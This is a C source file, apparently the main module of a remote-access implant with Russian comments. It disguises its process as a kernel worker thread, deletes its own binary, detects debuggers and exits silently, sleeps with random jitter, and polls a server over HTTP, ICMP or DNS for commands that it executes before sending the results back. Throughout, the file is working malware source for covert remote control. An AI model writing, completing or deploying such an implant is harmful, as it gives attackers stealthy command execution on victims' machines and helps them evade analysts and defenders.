#include "config.h"
#include "executable.h"
#include "transport.h"

#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include <sys/prctl.h> //for prctl()
#include <time.h>
#include <unistd.h>

//перед любым взаимодействием с сервером - INIT и в конце не забыть cleanup после каждого INIT!!!

static void sleep_jitter(int base_time) {
    int jitter = (rand() % 11) - 5; //число от -5 до +5
    int sleeps = jitter + base_time;
    if(sleeps < 1) {
        sleeps = 1;
    }
    sleep(sleeps);
}

static void mask_process_name(char* argv0) {
    //замена имени в ядре, видно в top
    prctl(PR_SET_NAME, "[kworker/0:1]", 0, 0, 0);

    //замена аргумента программы
    int len = strlen(argv0);
    if (len > 0) {
        memset(argv0, 0, len);
        strncpy(argv0, "[kworker/0:1]", len);
    }
}

int count = 0; //счетчик снов изза дебага
/**
 *
 * @return Статус проверки на антиотладку: 0 в случае 5 попыток работы агента (все 5 раз велась отладка)
*/
static int check_debugger() {
    if(count > 5) {
        return 0;
    }
    
    char buf[256];
    FILE* fd = fopen("/proc/self/status", "r");
    if(fd == NULL) {
        return 1;
    }

    while(fgets(buf, sizeof(buf), fd) != NULL) {
        if(strncmp(buf, "TracerPid:", 10) == 0) {
            int pid = atoi(buf + 10);
            if(pid != 0) {
                count++;
                sleep_jitter(100);
            }
            fclose(fd);
            break;
        }
    }
    return 1;
}

static void self_delete() {
    char path[1024];
    int len = readlink("/proc/self/exe", path, sizeof(path) - 1);
    if(len == -1) {
        return;
    }
    path[len] = '\0';

    int status = unlink(path);
    if(status == 0) {
        printf("Success\n");
    }
}

int main(int argc, char* argv[]) {
    mask_process_name(argv[0]); //маскировка имени процесса
    
    self_delete(); //для удаления исполняемого файла

    srand(time(NULL)); //привязка генератора ко времени для дрожания

    #if TRANSPORT == TRANSPORT_HTTP 
        TransportModule* active_channel = &http_transport;    
    #elif TRANSPORT == TRANSPORT_ICMP
        TransportModule* active_channel = &icmp_transport;
    #elif TRANSPORT == TRANSPORT_DNS
        TransportModule* active_channel = &dns_transport;
    #else
        printf("[MAIN] Channel is unknown.\n");
        return 1;
    #endif
    
    char task_id[5] = {0};
    char command[256] = {0};
    char result[4096] = {0};

    while(1) {
        int status = check_debugger();
        if(status == 0) {
            return 0; //тихое завершение работы    
        }

        memset(command, 0, sizeof(command));
        memset(result, 0, sizeof(result));
        printf("Подключение к серверу...\n");
        if(active_channel->init() == 0) {
            if(active_channel->get_command(command, task_id,  sizeof(command), sizeof(task_id), AGENT_ID) == 0) {
                active_channel->cleanup();
                execute_command(command, result, sizeof(result));
                sleep(1);
                
                //Для отправки результата
                active_channel->init();
                active_channel->send_result(task_id, result);
                active_channel->cleanup();
            } else {
                active_channel->cleanup();
                sleep_jitter(10);
            }
        }
        sleep_jitter(10);
    }

    return 0;
}
